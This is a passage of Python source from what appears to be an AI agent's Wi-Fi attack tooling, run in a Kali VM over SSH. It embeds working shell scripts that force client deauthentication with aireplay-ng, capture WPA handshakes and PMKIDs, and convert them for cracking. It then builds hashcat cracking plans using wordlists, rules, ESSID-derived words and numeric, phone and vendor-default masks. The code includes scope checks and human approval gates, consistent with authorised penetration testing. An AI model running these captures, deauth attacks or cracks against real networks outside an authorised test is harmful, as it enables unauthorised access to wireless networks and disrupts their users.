ROW=$(awk -F, -v b="$BSSID" 'tolower($1) ~ tolower(b){print; exit}' "$OUT.scan-01.csv" 2>/dev/null)
if [ -n "$ROW" ]; then
  echo "SEEN=yes"
  PROBE_CH=$(printf '%s' "$ROW" | awk -F, '{gsub(/ /,"",$4); print $4}')
  echo "OBSERVED_ESSID=$(printf '%s' "$ROW" | awk -F, '{gsub(/^ +| +$/,"",$NF); print $NF}')"
  if [ -z "$CH" ] || [ "$CH" = "0" ]; then CH="$PROBE_CH"; fi
else
  echo "SEEN=no"
fi
echo "CH=$CH"
CHOPT=""; [ -n "$CH" ] && CHOPT="-c $CH"
DJOB=""
if [ "$DEAUTH" = "1" ]; then
  # Confirm the adapter can actually INJECT before relying on deauth. A weak USB driver (notably
  # rtw88 on RTL8821CU) fails TX silently ("failed to get tx report from firmware"), so deauth
  # frames never leave the card and no handshake is ever forced — which looks like "no client".
  [ -n "$CH" ] && sudo -n iw dev "$MON" set channel "$CH" >/dev/null 2>&1
  INJ=$(timeout -k 3 15 sudo -n aireplay-ng --test "$MON" 2>&1)
  if printf '%s' "$INJ" | grep -qiE "Injection is working|appears to be working"; then echo "INJECTION=ok"; else echo "INJECTION=fail"; fi
  ( sleep 5; for i in 1 2 3 4; do sudo -n aireplay-ng --deauth 4 -a "$BSSID" ${CLIENT:+-c $CLIENT} "$MON" >/dev/null 2>&1; sleep 6; done ) &
  DJOB=$!
fi
timeout -k 5 "$DUR" sudo -n airodump-ng --bssid "$BSSID" $CHOPT --output-format pcap,csv -w "$OUT" "$MON" >/dev/null 2>&1
[ -n "$DJOB" ] && kill "$DJOB" >/dev/null 2>&1
echo "CAPFILES:"; ls -1 "$OUT"-01.* 2>/dev/null
HS=$(aircrack-ng "$OUT"-01.cap 2>/dev/null | grep -iE "handshake" | head -1)
echo "HANDSHAKE=${HS:+yes}"
hcxpcapngtool -o "$OUT.22000" "$OUT"-01.cap >/dev/null 2>&1
[ -s "$OUT.22000" ] && echo "HASH22000=yes" || echo "HASH22000=no"
sudo -n airmon-ng stop "$MON" >/dev/null 2>&1
echo "DONE"
'''
    repl = {"@IFACE@": shlex.quote(iface), "@BSSID@": shlex.quote(bssid.lower()),
            "@CH@": shlex.quote(str(channel or "")), "@DUR@": shlex.quote(str(duration)),
            "@OUT@": shlex.quote(out), "@DEAUTH@": "1" if deauth else "0",
            "@CLIENT@": shlex.quote(client or "")}
    for k, v in repl.items():
        tpl = tpl.replace(k, v)
    return tpl


def _pmkid_script(iface, bssid, channel, out, duration):
    """PMKID-only active capture, requiring a target filter and backend controls.
    Disassociation and rogue-client responses are explicitly disabled. The caller
    applies the shared PHY lock and restoration guard before executing this script.
    """
    # band suffix is mandatory in hcxdumptool 7.x: 2.4 GHz = 'a', 5 GHz = 'b'; unknown -> all freqs.
    try:
        c = int(channel)
        chopt = f"-c {c}{'a' if c <= 14 else 'b'}"
    except (TypeError, ValueError):
        chopt = "-F"
    tpl = r'''
set +e
IFACE=@IFACE@; BSSID=@BSSID@; OUT=@OUT@; DUR=@DUR@; CHOPT="@CHOPT@"
mkdir -p "$(dirname "$OUT")"
for CMD in hcxdumptool hcxpcapngtool timeout iw ip; do
  command -v "$CMD" >/dev/null || { echo ERROR=missing_dependency; echo "DEPENDENCY=$CMD"; exit 1; }
done
if iw dev "$IFACE" link 2>/dev/null | grep -q '^Connected to'; then
  echo ERROR=adapter_connected; exit 1
fi
HELP=$(hcxdumptool -h 2>&1; hcxdumptool --help 2>&1)
for OPT in --bpfc --bpf --disable_disassociation --m2max --associationmax --proberesponsetx; do
  printf '%s' "$HELP" | grep -q -- "$OPT" || { echo ERROR=unsupported_backend; echo "MISSING_OPTION=$OPT"; exit 1; }
done
hcxdumptool --version 2>/dev/null | head -1 | sed 's/^/BACKEND_VERSION=/'
MAC=$(printf '%s' "$BSSID" | tr -d ':' | tr 'A-F' 'a-f')
if ! hcxdumptool --bpfc="wlan addr3 $MAC" > "$OUT.bpf" 2>"$OUT.filter.log" || [ ! -s "$OUT.bpf" ]; then
  echo ERROR=target_filter_failed; exit 1
fi
echo PROFILE=pmkid_only
timeout -k 5 "$DUR" sudo -n hcxdumptool -i "$IFACE" $CHOPT --bpf="$OUT.bpf" --disable_disassociation --m2max=0 --proberesponsetx=0 --associationmax=1 -w "$OUT.pcapng" -t 5 >"$OUT.backend.log" 2>&1
echo "RC=$?"
hcxpcapngtool -o "$OUT.22000" "$OUT.pcapng" >"$OUT.convert.log" 2>&1
if [ -s "$OUT.22000" ]; then
  echo "HASH22000=yes"
  grep -qiE '^WPA\*01' "$OUT.22000" && echo "PMKID=yes" || echo "PMKID=no"
else
  echo "HASH22000=no"; echo "PMKID=no"
fi
'''
    repl = {"@IFACE@": shlex.quote(iface), "@BSSID@": shlex.quote(bssid.lower()),
            "@OUT@": shlex.quote(out), "@DUR@": shlex.quote(str(duration)), "@CHOPT@": chopt}
    for k, v in repl.items():
        tpl = tpl.replace(k, v)
    return tpl


def _scan_script(iface, out, duration):
    """Bounded neighbourhood scan: monitor on -> airodump-ng (all APs) -> monitor off -> print the
    CSV so the Mac side can parse it. No target, BSSID, SSID or channel is baked in here."""
    tpl = r'''
set +e
IFACE=@IFACE@; OUT=@OUT@; DUR=@DUR@
mkdir -p "$(dirname "$OUT")"
sudo -n airmon-ng start "$IFACE" >/dev/null 2>&1
MON=$(iw dev | awk '/Interface/{i=$2}/type monitor/{print i}' | head -1)
if [ -z "$MON" ]; then echo "MON=NONE"; exit 0; fi
echo "MON=$MON"
timeout -k 5 "$DUR" sudo -n airodump-ng --output-format csv -w "$OUT" "$MON" >/dev/null 2>&1
sudo -n airmon-ng stop "$MON" >/dev/null 2>&1
echo "CSV_BEGIN"
cat "$OUT-01.csv" 2>/dev/null
echo "CSV_END"
echo "DONE"
'''
    for k, v in {"@IFACE@": shlex.quote(iface), "@OUT@": shlex.quote(out),
                 "@DUR@": shlex.quote(str(duration))}.items():
        tpl = tpl.replace(k, v)
    return tpl


def _parse_ap_csv(text):
    """Parse airodump-ng's CSV AP section into [{bssid, channel, essid, power, privacy}]. Columns
    are read by the header row, not fixed offsets, so it survives airodump layout changes — nothing
    hard-coded. power (dBm, nearer 0 = stronger) and privacy let callers rank/show the list."""
    aps, header = [], None
    for raw in text.splitlines():
        line = raw.strip()
        if not line:
            continue
        if line.startswith("Station MAC"):   # the client section begins; APs are done
            break
        cols = [c.strip() for c in raw.split(",")]
        if line.startswith("BSSID"):          # header row -> map column name to index
            header = {name.lower(): i for i, name in enumerate(cols)}
            continue
        if header is None or not _is_bssid(cols[0]):
            continue
        def col(name, default=""):
            i = header.get(name)
            return cols[i] if i is not None and i < len(cols) else default
        aps.append({"bssid": cols[0].lower(), "channel": col("channel"), "essid": col("essid"),
                    "power": col("power"), "privacy": col("privacy")})
    return aps


def _power_val(ap):
    """airodump Power as an int for sorting (nearer 0 = stronger); unknown/invalid sinks to the end."""
    try:
        p = int(ap.get("power") or -999)
        return p if p != 0 else -999   # 0 means 'never got a signal reading'
    except (TypeError, ValueError):
        return -999


def _scan_aps(ctx, iface, duration=20):
    """Scan the air and return every AP seen as [{bssid, channel, essid}] (or None if monitor mode
    could not start). The one place a neighbourhood scan happens; callers filter it."""
    out = f"{_WIFI_CAP_DIR}/scan-{uuid.uuid4().hex[:8]}"
    proc = _ssh_exec(ctx, _guard_radio_script(_scan_script(iface, out, duration)), duration + 60)
    sout = proc.stdout or ""
    if "MON=NONE" in sout or re.search(r'^ERROR=', sout, re.M):
        return None, sout
    csv = sout.split("CSV_BEGIN", 1)[-1].split("CSV_END", 1)[0] if "CSV_BEGIN" in sout else ""
    return _parse_ap_csv(csv), sout


def _resolve_essid(ctx, essid, iface, duration=20):
    """APs whose ESSID matches `essid` (exact, case-insensitive). Never guesses a BSSID."""
    aps, sout = _scan_aps(ctx, iface, duration)
    if aps is None:
        return None, sout
    want = essid.strip().lower()
    return [ap for ap in aps if ap["essid"].lower() == want], sout


def _router_prefix(mac):
    """The first five octets of a MAC — a router's radios / virtual BSSIDs share this and differ
    only in the last octet (the 2.4 vs 5 GHz, guest-SSID, mesh case)."""
    return mac.strip().lower().rsplit(":", 1)[0]


def _same_router_aps(aps, mac):
    """APs on air whose BSSID shares the router prefix of `mac` — i.e. the real BSSID(s) behind a
    label/base MAC or an adjacent address. Generic: the prefix comes from the input, nothing fixed."""
    pfx = _router_prefix(mac)
    return [ap for ap in (aps or []) if _router_prefix(ap["bssid"]) == pfx]


def _cap_meta_path(run_id):
    if not re.fullmatch(r"[0-9a-f]{6,32}", run_id or ""):
        return None
    return Path(os.path.expanduser(f"~/.aunda/cap-{run_id}.json"))


def _cap_meta_save(run_id, meta):
    p = _cap_meta_path(run_id)
    if not p:
        return
    try:
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(json.dumps(meta))
    except Exception:
        pass


def _cap_meta_load(run_id):
    p = _cap_meta_path(run_id)
    try:
        return json.loads(p.read_text()) if p else None
    except Exception:
        return None


def _cap_launch_script(out, script):
    """Run a capture/pmkid script DETACHED in the VM (so the SSH call returns at once and never
    stalls the gateway event loop). Its key=value stdout goes to <out>.stdout; a final marker and
    the process-alive check let wifi_capture(action='status') tell running from done."""
    jq = shlex.quote(out)
    # Marker follows the subshell's EXIT cleanup, including early failures.
    body = "trap ':' TERM INT HUP\n(\n" + script + '\n)\necho __CAP_DONE__\n'
    return ("set +e\n"
            f"mkdir -p {shlex.quote(_WIFI_CAP_DIR)}\n"
            f"cat > {jq}.sh <<'AUNDA_CAP_EOF'\n{body}\nAUNDA_CAP_EOF\n"
            f"if command -v setsid >/dev/null 2>&1; then setsid nohup bash {jq}.sh > {jq}.stdout 2>&1 &\n"
            f"else nohup bash {jq}.sh > {jq}.stdout 2>&1 & fi\n"
            f"echo $! > {jq}.pgid\n"
            "echo STARTED\n")


def _cap_read(ctx, out, timeout=30):
    """(stdout, alive, done) for a detached capture. done = finished marker present OR process gone."""
    jq = shlex.quote(out)
    s = (f'echo __O_BEGIN__\ncat {jq}.stdout 2>/dev/null\necho __O_END__\n'
         f'PG=$(cat {jq}.pgid 2>/dev/null)\n'
         f'if [ -n "$PG" ] && kill -0 "$PG" 2>/dev/null; then echo ALIVE=yes; else echo ALIVE=no; fi\n')
    o = (_ssh_exec(ctx, s, timeout).stdout or "")
    stdout = o.split("__O_BEGIN__", 1)[-1].split("__O_END__", 1)[0] if "__O_BEGIN__" in o else ""
    alive = "ALIVE=yes" in o
    done = ("__CAP_DONE__" in stdout) or not alive
    return stdout.strip("\n"), alive, done


def _capture_finish(ctx, run_id, session_id, out, sout, meta):
    """Parse a finished capture's stdout and build the result record (handshake or pmkid)."""
    bssid = meta.get("bssid", "")
    essid = meta.get("essid", "") or ""
    deauth = bool(meta.get("deauth"))
    method = meta.get("method", "handshake")
    chan = meta.get("chan")
    iface = meta.get("iface", "wlan0")
    mode = meta.get("mode")
    diagnostics = dict(line.split("=", 1) for line in sout.splitlines() if "=" in line
                       and line.split("=", 1)[0] in ("ERROR", "CLEANUP", "STOPPED", "BACKEND_VERSION", "RC"))

    if method == "pmkid":
        p = dict(line.split("=", 1) for line in sout.splitlines()
                 if "=" in line and line.split("=", 1)[0] in ("HASH22000", "PMKID", "RC"))
        hash_ok = p.get("HASH22000") == "yes"
        pmkid = p.get("PMKID") == "yes"
        record = {"run_id": run_id, "session_id": session_id, "event": "wifi_capture", "approval": mode,
                  "runs_on": _runs_on(ctx, "vm"),
                  "method": "pmkid", "bssid": bssid, "essid": essid, "channel": chan, "deauth": False,
                  "backend": "parallels", "vm": _vm_name(ctx),
                  "pmkid_captured": pmkid, "handshake_captured": False, "hash22000_ready": hash_ok,
                  "capture_pcapng": f"{out}.pcapng", "capture_22000": f"{out}.22000" if hash_ok else None,
                  "ts": time.time(), "raw_tail": sout.strip()[-400:]}
        record.update(cleanup=diagnostics.get("CLEANUP", "unknown"),
                      backend_version=diagnostics.get("BACKEND_VERSION"),
                      returncode=diagnostics.get("RC"),
                      state=("interrupted" if "__CAP_DONE__" not in sout else
                             "canceled" if diagnostics.get("STOPPED") == "yes" else "finished"))
        if diagnostics.get("ERROR"):
            record.update(error=diagnostics["ERROR"], state="failed", hash22000_ready=False,
                          pmkid_captured=False, capture_22000=None)
        elif diagnostics.get("RC") not in (None, "0", "124", "130"):
            record.update(error="pmkid_backend_failed", state="failed")
        if record["cleanup"] == "failed":
            record["cleanup_warning"] = "Adapter restoration failed; inspect it before another radio job."
        if not hash_ok:
            record["warning"] = ("No suitable PMKID/EAPOL captured. Check AP security, channel and driver diagnostics; "
                                 "PMF alone does not establish PMKID availability. For confirmed WPA2-PSK, "
                                 "prefer an owner-controlled test-client reconnect. Do not automatically "
                                 "fall back to deauth or use the WPA2 route for SAE-only/Enterprise.")
        _save_artifact(ctx, session_id, record)
        _audit(ctx, {"ts": record["ts"], "run_id": run_id, "session_id": session_id, "event": "wifi_capture",
                     "bssid": bssid, "approval": mode, "method": "pmkid", "hash22000_ready": hash_ok})
        return json.dumps(record, ensure_ascii=False)

    parsed = dict(line.split("=", 1) for line in sout.splitlines() if "=" in line and line.split("=", 1)[0]
                  in ("MON", "CH", "SEEN", "OBSERVED_ESSID", "HANDSHAKE", "HASH22000", "POWERSAVE", "INJECTION"))
    handshake = parsed.get("HANDSHAKE") == "yes"
    hash_ok = parsed.get("HASH22000") == "yes"
    seen = parsed.get("SEEN")
    observed_essid = (parsed.get("OBSERVED_ESSID") or "").strip()
    injection = parsed.get("INJECTION")
    power_save = parsed.get("POWERSAVE")
    record = {"run_id": run_id, "session_id": session_id, "event": "wifi_capture", "approval": mode,
              "runs_on": _runs_on(ctx, "vm"),
              "bssid": bssid, "essid": essid, "channel": parsed.get("CH") or chan, "deauth": deauth,
              "backend": "parallels", "vm": _vm_name(ctx), "monitor_iface": parsed.get("MON"),
              "bssid_seen_on_air": None if seen is None else seen == "yes", "observed_essid": observed_essid,
              "handshake_captured": handshake, "hash22000_ready": hash_ok,
              "injection": injection, "power_save": power_save,
              "capture_cap": f"{out}-01.cap", "capture_22000": f"{out}.22000" if hash_ok else None,
              "ts": time.time(), "raw_tail": sout.strip()[-400:]}
    record.update(cleanup=diagnostics.get("CLEANUP", "unknown"),
                  state=("interrupted" if "__CAP_DONE__" not in sout else
                         "canceled" if diagnostics.get("STOPPED") == "yes" else "finished"))
    if diagnostics.get("ERROR"):
        record.update(error=diagnostics["ERROR"], state="failed")
    if record["cleanup"] == "failed":
        record["cleanup_warning"] = "Adapter restoration failed; inspect it before another radio job."
    _save_artifact(ctx, session_id, record)
    _audit(ctx, {k: record[k] for k in ("ts", "run_id", "session_id", "event", "bssid", "approval",
                                        "handshake_captured", "hash22000_ready")})
    if parsed.get("MON") == "NONE":
        record["error"] = "monitor mode could not be enabled (adapter passed through to the VM? driver loaded?)"
    elif seen == "no":
        aps, _tail = _scan_aps(ctx, iface)
        siblings = _same_router_aps(aps, bssid)
        record["related_bssids"] = siblings
        if siblings:
            shown = ", ".join(f"{a['bssid']} (essid='{a['essid'] or '?'}' ch {a['channel'] or '?'})"
                              for a in siblings)
            record["error"] = (f"BSSID {bssid} is not on air, but the same router is broadcasting: {shown}. "
                               "Capture the one you want by its real BSSID (add it to wifi-scope first), or "
                               f"call wifi_capture(essid=...) to let the tool resolve it. Do NOT deauth {bssid}.")
        else:
            record["error"] = (f"BSSID {bssid} was not seen on air, and no AP sharing its router prefix "
                               f"({_router_prefix(bssid)}:xx) is in range either. Check the address, the "
                               "adapter's band (2.4 vs 5 GHz), range, or whether the AP is powered on.")
    elif deauth and injection == "fail" and not handshake:
        record["error"] = ("Adapter INJECTION FAILED — the deauth frames were not transmitted, so no "
                           "handshake could be forced (this is the driver/adapter, not a missing client). "
                           "The RTL8821CU 'rtw88' driver is a known-bad injector. Fix: use an "
                           "injection-capable adapter/driver (e.g. the morrownr/8821cu DKMS driver, or an "
                           "Alfa AWUS036ACH / mt7612u), or try a clientless PMKID capture instead.")
    elif not handshake and seen == "yes":
        record["warning"] = ("On air but no handshake captured. If a client is connected, pass its MAC as "
                             "`client` and enable deauth; if NO client is associated, deauth cannot help — "
                             "use method='pmkid' (clientless) instead.")
        if power_save == "on":
            record["warning"] += " Note: power_save is still ON (could not disable it) — frames may be dropped."
    elif observed_essid and essid and observed_essid.lower() != essid.lower():
        record["warning"] = (f"BSSID {bssid} is on air but broadcasts ESSID '{observed_essid}', not the "
                             f"'{essid}' you named — confirm this is the intended network before cracking.")
    return json.dumps(record, ensure_ascii=False)


def wifi_capture(ctx, args, session_id="", **kwargs):
    """Capture a WPA handshake / PMKID from an AUTHORIZED AP, DETACHED in the VM (so it never stalls
    the gateway). action='start' launches + briefly polls; 'status' polls; 'cancel' stops."""
    action = (args.get("action") or "start").strip().lower()
    if action not in ("start", "status", "cancel"):
        action = "start"

    # ---- poll / stop a running detached capture ----
    if action in ("status", "cancel"):
        run_id = (args.get("run_id") or "").strip().lower()
        if not re.fullmatch(r"[0-9a-f]{6,32}", run_id):
            return json.dumps({"error": "status/cancel needs the run_id returned by action='start'."})
        out = f"{_WIFI_CAP_DIR}/{run_id}"
        ok_vm, detail = _vm_reachable(ctx)
        if not ok_vm:
            return json.dumps({"error": f"Kali VM unreachable — {detail}", "run_id": run_id})
        if action == "cancel":
            stdout, alive, done = _cap_read(ctx, out)
            if done:
                return _capture_finish(ctx, run_id, session_id, out, stdout, _cap_meta_load(run_id) or {})
            jq = shlex.quote(out)
            _ssh_exec(ctx, (f'PG=$(cat {jq}.pgid 2>/dev/null)\n'
                            'case "$PG" in ""|*[!0-9]*) exit 1;; esac\n'
                            '[ "$PG" -gt 1 ] || exit 1\n'
                            f'ps -p "$PG" -o args= | grep -F -- {shlex.quote(out + ".sh")} >/dev/null || exit 1\n'
                            'sudo -n kill -TERM -- -"$PG" 2>/dev/null || kill -TERM -"$PG" 2>/dev/null\n'
                            'pkill -TERM -P "$PG" 2>/dev/null; kill -TERM "$PG" 2>/dev/null\n'), 30)
            _audit(ctx, {"ts": time.time(), "run_id": run_id, "session_id": session_id,
                         "event": "wifi_capture", "status": "cancel_requested"})
            stdout, alive, done = _cap_read(ctx, out)
            if done:
                return _capture_finish(ctx, run_id, session_id, out, stdout, _cap_meta_load(run_id) or {})
            return json.dumps({"run_id": run_id, "state": "cancel_requested", "alive": alive,
                               "message": "Stop requested; poll status to verify process exit and adapter cleanup."})
        stdout, alive, done = _cap_read(ctx, out)
        if not done:
            return json.dumps({"run_id": run_id, "state": "capturing", "alive": alive,
                               "runs_on": _runs_on(ctx, "vm"),
                               "message": f"Capture still running. Poll wifi_capture(action='status', run_id='{run_id}')."})
        return _capture_finish(ctx, run_id, session_id, out, stdout, _cap_meta_load(run_id) or {})

    # ---- start a new capture ----
    run_id = uuid.uuid4().hex[:12]
    try:
        bssid = (args.get("bssid") or "").strip()
        essid = (args.get("essid") or "").strip()
        channel = args.get("channel")
        duration = max(15, min(int(args.get("duration", 90)), 600))
        deauth = bool(args.get("deauth", False))
        client = (args.get("client") or "").strip()
        method = (args.get("method") or "handshake").strip().lower()
        if method not in ("handshake", "pmkid"):
            raise ValueError("method must be handshake | pmkid")
        if method == "pmkid" and (deauth or client):
            raise ValueError("PMKID-only mode does not accept deauth or a client target")
        initial_wait = max(0, min(int(args.get("initial_wait", 20) or 0), 120))
        iface = ctx.get_config("wifi_iface", default="wlan0") or "wlan0"
        if not _is_bssid(bssid) and not essid:
            return json.dumps({"error": "give a bssid (AA:BB:CC:DD:EE:FF) or an essid to resolve by scan",
                               "run_id": run_id})

        # Authorize on whatever identity we have so far: a known BSSID, or the ESSID we are about
        # to resolve. You can only resolve/capture a target already in wifi-scope.
        ok_auth, why = _wifi_authorized(bssid, essid)
        if not ok_auth:
            _audit(ctx, {"ts": time.time(), "run_id": run_id, "session": session_id, "event": "wifi_capture",
                         "bssid": bssid, "essid": essid, "mode": "blocked", "reason": why})
            return json.dumps({"error": f"Out of wifi-scope — not run. {why}", "run_id": run_id})

        ok_vm, detail = _vm_reachable(ctx)
        if not ok_vm:
            return json.dumps({"error": f"Kali VM unreachable — not run. {detail}", "run_id": run_id})

        # No usable BSSID but an authorized ESSID: resolve the real BSSID + channel by scanning,
        # instead of trusting a hand-typed MAC. Never guess when several APs share the ESSID.
        if not _is_bssid(bssid):
            matches, _tail = _resolve_essid(ctx, essid, iface)
            if matches is None:
                return json.dumps({"error": "monitor mode could not be enabled for the scan (adapter "
                                   "passed through to the VM? driver loaded?)", "run_id": run_id})
            if not matches:
                return json.dumps({"error": f"ESSID '{essid}' was not seen on air — out of range, off, or the "
                                   "adapter's band does not cover it.", "run_id": run_id, "resolved": []})
            if len(matches) > 1:
                return json.dumps({"error": f"ESSID '{essid}' resolves to {len(matches)} BSSIDs (e.g. 2.4/5 GHz "
                                   "radios) — call wifi_capture again with the exact bssid you want.",
                                   "run_id": run_id, "resolved": matches})
            bssid = matches[0]["bssid"]
            if channel in (None, "", 0, "0") and matches[0]["channel"]:
                channel = matches[0]["channel"]
            # re-check authorization now that we have the concrete BSSID (ESSID stays the scope anchor)
            ok_auth, why = _wifi_authorized(bssid, essid)
            if not ok_auth:
                return json.dumps({"error": f"resolved BSSID {bssid} is out of wifi-scope. {why}", "run_id": run_id})

        desc = (f"WiFi capture in VM '{_vm_name(ctx)}': bssid={bssid} essid={essid or '-'} method={method} "
                f"channel={channel or 'auto'} duration={duration}s deauth={'ON' if deauth else 'off'}"
                f"{' client=' + client if client else ''}. {why}")
        synth_cmd = f"wifi_capture {bssid} method={method} dur={duration} deauth={deauth}"
        # deauth is disruptive, so it stays gated by a FRESH human approval — but only once per
        # (session, BSSID) while the auto-approve window is open, not on every capture of the same
        # authorized AP. A new target, or a new/expired session, prompts again.
        if deauth:
            dkey = (session_id, bssid.lower())
            if dkey in _deauth_approved and _autoapprove_left() != 0:
                mode = "auto"
            elif ask_once(synth_cmd, desc, rule_key=f"wifi_deauth:{uuid.uuid4().hex}"):
                mode = "manual"
                _deauth_approved.add(dkey)
            else:
                mode = None
        elif _autoapprove_left() != 0:
            mode = "auto"
        elif _autoapprove_default(ctx) and _unlock_autoapprove(ctx, session_id):
            mode = "auto"
        else:
            mode = "manual" if ask_once(synth_cmd, desc, rule_key="wifi_capture") else None
        if not mode:
            _audit(ctx, {"ts": time.time(), "run_id": run_id, "session": session_id, "event": "wifi_capture",
                         "bssid": bssid, "mode": "denied"})
            return json.dumps({"denied": True, "run_id": run_id,
                               "message": "No human approval; capture not run. Do not retry without user instruction."})

        out = f"{_WIFI_CAP_DIR}/{run_id}"
        try:
            chan = int(channel) if channel not in (None, "", "0", 0) else None
        except (TypeError, ValueError):
            chan = None

        script = (_pmkid_script(iface, bssid, chan, out, duration) if method == "pmkid"
                  else _capture_script(iface, bssid, chan, out, duration, deauth, client))
        script = _guard_radio_script(script)
        meta = {"bssid": bssid, "essid": essid, "deauth": deauth, "method": method,
                "chan": chan, "iface": iface, "mode": mode}
        _cap_meta_save(run_id, meta)
        proc = _ssh_exec(ctx, _cap_launch_script(out, script), 45)
        if "STARTED" not in (proc.stdout or ""):
            return json.dumps({"error": "could not launch the capture in the VM.", "run_id": run_id,
                               "detail": (proc.stderr or proc.stdout or "").strip()[-300:]})

        # Briefly poll so a fast result (or an immediate error) comes back in this call; longer
        # captures return 'capturing' and are polled with action='status'.
        stdout, done = "", False
        deadline = time.time() + initial_wait
        while True:
            stdout, _alive, done = _cap_read(ctx, out)
            if done or time.time() >= deadline:
                break
            time.sleep(min(5, max(1, initial_wait // 4 or 1)))
        if done:
            return _capture_finish(ctx, run_id, session_id, out, stdout, meta)
        return json.dumps({"run_id": run_id, "state": "capturing", "runs_on": _runs_on(ctx, "vm"),
                           "approval": mode, "bssid": bssid, "method": method,
                           "message": (f"Capture running detached (~{duration}s). Poll with "
                                       f"wifi_capture(action='status', run_id='{run_id}'), or stop with "
                                       "action='cancel'.")}, ensure_ascii=False)
    except subprocess.TimeoutExpired:
        return json.dumps({"error": "transport timed out launching the capture; check the VM.", "run_id": run_id})
    except Exception as exc:
        return json.dumps({"error": str(exc), "run_id": run_id})


# ---- wifi: offline crack (no radio) --------------------------------------------------------
# WPA2-PSK validates a passphrase OFFLINE and all-or-nothing (PBKDF2-HMAC-SHA1, 4096 iterations,
# salted with the ESSID), so there is no per-character timing signal to exploit and raw brute
# force is the LEAST efficient use of time. The staged "auto" plan therefore runs the phases that
# crack the most keys per second first (wordlist, then rules), then high-probability masks
# (8-digit, vendor/ISP defaults), and treats exhaustive a-z/a-z0-9 as a last, GPU-only resort.
# Phases run detached in the VM (survive the SSH call), so a crack can run with no time cap and be
# polled/cancelled — see wifi_crack(action=...). Cracking needs no root, so no sudo here.

# A WPA2 passphrase is 8-63 chars by standard, so a pure-digit mask shorter than 8 can never match
# an offline handshake (a 4-digit secret is a WPS PIN — a different, online attack). Floor at 8.
_WPA2_MIN_LEN = 8
# Ordered by cracks-per-second. essid_seed is cheap and high-yield (human keys are often the
# network name + a suffix) so it rides high; phone_th catches the common 10-digit TH-mobile key.
# mixed9 (upper+lower+2 digits) is NOT here by default — it is huge on CPU; opt in via phase_order.
_DEFAULT_PHASE_ORDER = ["wordlist", "rules", "essid_seed", "digits", "phone_th",
                        "vendor", "lower", "loweralnum", "combinator"]
# Common consumer-router default-key shapes, attacked as masks (uppercase hex is the frequent one).
_HEX_UPPER = "0123456789ABCDEF"
# Digit-mask lengths the auto 'digits' phase tries when the caller gives no explicit digit_len.
_DEFAULT_DIGIT_LENGTHS = [8, 9, 10]


def _essid_seed_words(essid):
    """Base words derived from the ESSID for the essid_seed phase; hashcat rules then capitalize and
    append digits/years (so 'Jpn' -> 'Jpn2024', 'Jpn5!' ...). Generic: nothing network-specific is
    hard-coded, it is only the name the operator's own scan reported."""
    e = (essid or "").strip()
    if not e:
        return []
    words = {e, e.lower()}
    for extracted in (re.sub(r"[^A-Za-z0-9]", "", e), re.sub(r"[^A-Za-z]", "", e)):
        if extracted:
            words.add(extracted)
            words.add(extracted.lower())
    for part in re.split(r"[^A-Za-z0-9]+", e):   # split 'Jpn_5.G' -> Jpn, 5, G
        if len(part) >= 3:
            words.add(part)
            words.add(part.lower())
    return sorted(w for w in words if w)


def _vm_token(p):
    """A shell token for a VM-side path that stays injection-safe AND lets a leading `~/` expand to
    the VM user's home (shlex.quote alone would freeze the tilde as a literal)."""
    p = p or ""
    if p == "~":
        return '"$HOME"'
    if p.startswith("~/"):
        return '"$HOME"/' + shlex.quote(p[2:])
    return shlex.quote(p)


def _crack_specs(token, wordlist, rule, mask, digit_lengths, essid, extra_words=None, mask_charset=""):
    """Map a phase-order token to one or more hashcat attack specs. Each spec is the argv AFTER
    `hashcat -m 22000 <opts>`: charset flags, `-a <mode>`, the literal `"$H"` (bash expands it in
    the driver), then the positional dict/mask. Every dynamic token is made injection-safe here
    (paths via _vm_token, masks via shlex.quote) so the generated driver line is safe. essid_seed
    reads "$SEED" (seed wordlist the driver writes) and runs when there is an ESSID OR extra_words;
    mask_charset (e.g. '?l?d') makes the mask attack's custom set #1 (?1)."""
    q = shlex.quote
    wl = _vm_token(wordlist)
    lengths = [max(_WPA2_MIN_LEN, min(int(n), 16)) for n in (digit_lengths or _DEFAULT_DIGIT_LENGTHS)]
    lengths = sorted(dict.fromkeys(lengths))            # dedupe, keep ascending (cheapest first)
    if token == "wordlist":
        return [("wordlist", f'-a 0 "$H" {wl}')]
    if token == "rules":
        return [("rules", f'-a 0 -r {_vm_token(rule)} "$H" {wl}')]
    if token == "essid_seed":
        # base words from the ESSID (+ any extra_words) with the same rule set; driver writes "$SEED".
        return [("essid_seed", f'-a 0 -r {_vm_token(rule)} "$H" "$SEED"')] if (_essid_seed_words(essid) or extra_words) else []
    if token == "digits":
        return [(f"digits{n}", f'-a 3 "$H" {q("?d" * n)}') for n in lengths]
    if token == "phone_th":
        # TH mobile numbers are 10 digits starting with 0 -> fix the leading 0, brute the other 9.
        return [("phone_th", f'-a 3 "$H" {q("0" + "?d" * 9)}')]
    if token == "vendor":
        return [("vendor_hex10", f'-1 {q(_HEX_UPPER)} -a 3 "$H" {q("?1" * 10)}'),
                ("vendor_hex8", f'-1 {q(_HEX_UPPER)} -a 3 "$H" {q("?1" * 8)}'),
                ("vendor_upper8", f'-a 3 "$H" {q("?u" * 8)}')]
    if token == "lower":
        return [("lower8", f'-a 3 "$H" {q("?l" * 8)}')]
    if token == "loweralnum":
        return [("loweralnum8", f'-1 {q("?l?d")} -a 3 "$H" {q("?1" * 8)}')]
    if token == "mixed9":
        # upper + 6 lower + 2 digits (e.g. 'Jpnnnnn19'); ~8e11 keyspace -> GPU/opt-in, not default.
        return [("mixed9", f'-a 3 "$H" {q("?u" + "?l" * 6 + "?d?d")}')]
    if token == "combinator":
        return [("combinator", f'-a 1 "$H" {wl} {wl}')]
    if token == "mask":
        if not mask:
            return []
        cs = f'-1 {q(mask_charset)} ' if mask_charset else ''
        return [("mask", f'{cs}-a 3 "$H" {q(mask)}')]
    return []


def _crack_plan(attack, wordlist, rule, mask, digit_lengths, phase_order, essid="",
                extra_words=None, mask_charset=""):
    """The ordered [(name, spec)] the driver will run. attack='auto' expands phase_order; a single
    attack mode yields just that one phase."""
    if attack == "auto":
        tokens = phase_order or _DEFAULT_PHASE_ORDER
    else:
        tokens = [attack]
    plan = []
    for tok in tokens:
        plan.extend(_crack_specs(tok, wordlist, rule, mask, digit_lengths, essid, extra_words, mask_charset))
    return plan


def _crack_launch_script(jobdir, cap, total_budget, phase_cap, plan, seed_words=None,
                         hashcat_bin="hashcat", hc_opts=""):
    """Write a detached driver into the backend (VM over SSH, or the Mac host locally) and start it
    so it outlives the launching call. The driver runs the plan in order, stops at the first cracked
